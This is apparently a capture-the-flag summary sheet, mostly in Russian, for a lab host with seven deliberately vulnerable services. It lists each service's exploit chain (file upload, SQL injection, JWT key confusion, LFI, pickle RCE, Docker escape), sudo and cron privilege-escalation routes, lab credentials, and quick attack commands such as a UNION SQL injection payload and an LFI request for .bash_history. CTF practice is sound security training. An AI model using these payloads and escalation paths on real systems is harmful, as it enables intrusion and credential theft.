# AUESCity CTF — 192.168.101.25

**Дата:** 2026-05-12 | **IP:** 192.168.101.25 | **Формат флагов:** `natctf{REDACTED}`

---

## Сервисы

| Порт | Сервис | Стек | Уязвимость | Статус |
|------|--------|------|------------|--------|
| 8001 | CityHall | Apache / PHP | File Upload + Cron PrivEsc | ✅ Done |
| 8002 | Hospital MIS | Python / Flask | SQLi → SSH Key → Python LibHijack | ✅ Done |
| 8003 | Mall | Node.js / Express | JWT Key Confusion + SUID PATH Inject | ✅ Done |
| 8004 | Police | Apache / PHP | LFI → .bash_history → sudo vim | ✅ Done |
| 8005 | University | Python / Flask | SQLi + File Upload + Python LibHijack | ✅ Done |
| 8006 | ISP | Apache / vsftpd / Docker | Anonymous FTP → Docker Escape | ✅ Done |
| 8007 | Bank | Python / Flask | Pickle Deserialization RCE + Cron | ✅ Done |

---

## Все флаги

| # | Сервис | Flag (user) | Flag (root) |
|---|--------|-------------|-------------|
| 1 | CityHall 8001 | `natctf{REDACTED}` | `natctf{REDACTED}` |
| 2 | Hospital 8002 | `natctf{REDACTED}` | `natctf{REDACTED}` |
| 3 | Mall 8003 | `natctf{REDACTED}` | `natctf{REDACTED}` |
| 4 | Police 8004 | `natctf{REDACTED}` | `natctf{REDACTED}` |
| 5 | University 8005 | `natctf{REDACTED}` | `natctf{REDACTED}` |
| 6 | ISP 8006 | `natctf{REDACTED}` | `natctf{REDACTED}` |
| 7 | Bank 8007 | `natctf{REDACTED}` | `natctf{REDACTED}` |

---

## Учётки

| User | Password | Где используется |
|------|----------|-----------------|
| admin | `[redacted]` | CityHall old-admin panel |
| admin | `[redacted]` | Hospital SQLite |
| doctor | `[redacted]` | Hospital SQLite + SSH passphrase |
| nurse | `nurse123` | Hospital SQLite |
| admin | `adm1n_m4ll_2025` | Mall SQLite |
| malluser | `[redacted]` | Mall SQLite + SSH |
| manager | `manager123` | Mall SQLite |
| policeuser | `[redacted]` | SSH (из .bash_history) |
| unistudent | `student2025` | SSH |
| ispuser | `[redacted]` | SSH (из FTP credentials.txt) |
| john_doe | `12345` | Bank (из old_clients.csv) |
| bankuser | `[redacted]` | SSH |

---

## SSH доступ

```bash
# Hospital — ключ + passphrase
curl http://192.168.101.25:8002/.well-known/staff.key -o staff.key && chmod 600 staff.key
ssh -i staff.key doctor@192.168.101.25   # passphrase: [redacted]

# Все остальные — по паролю
ssh policeuser@192.168.101.25   # [redacted]
ssh malluser@192.168.101.25     # [redacted]
ssh unistudent@192.168.101.25   # student2025
ssh ispuser@192.168.101.25      # [redacted]
ssh bankuser@192.168.101.25     # [redacted]
```

---

## Sudo правила (privesc)

| User | Sudo rule | Метод |
|------|-----------|-------|
| doctor | `python3 /opt/hospital_report.py` | Python Library Hijack |
| policeuser | `vim /var/log/police_access.log` | GTFOBins (`:set shell=`) |
| unistudent | `python3 /opt/university_report.py` | Python Library Hijack |

---

## Cron-скрипты (privesc)

| Скрипт | Cron | Writable by | Действие |
|--------|------|-------------|----------|
| `/opt/cityhall_cleanup.sh` | каждые 5 мин | www-data | дописываем команду |
| `/opt/bank_backup.sh` | каждые 5 мин | www-data | дописываем команду |

---

## Быстрые векторы

```bash
# 8001 CityHall: robots → zip → MD5 → upload shell → cron
curl http://192.168.101.25:8001/robots.txt

# 8002 Hospital: SQLi login bypass / UNION dump
' UNION SELECT 1,username,password,role,notes FROM users--

# 8003 Mall: JWT Key Confusion (RS256 → HS256 + pubkey)
curl http://192.168.101.25:8003/api/keys

# 8004 Police: LFI .bash_history
curl 'http://192.168.101.25:8004/police/reports.php?file=/home/policeuser/.bash_history'

# 8005 University: SQLi login bypass / file upload
username=admin'--&password=x

# 8006 ISP: anonymous FTP
ftp 192.168.101.25  # anonymous / ""

# 8007 Bank: robots → csv → login → pickle RCE
curl http://192.168.101.25:8007/robots.txt
```
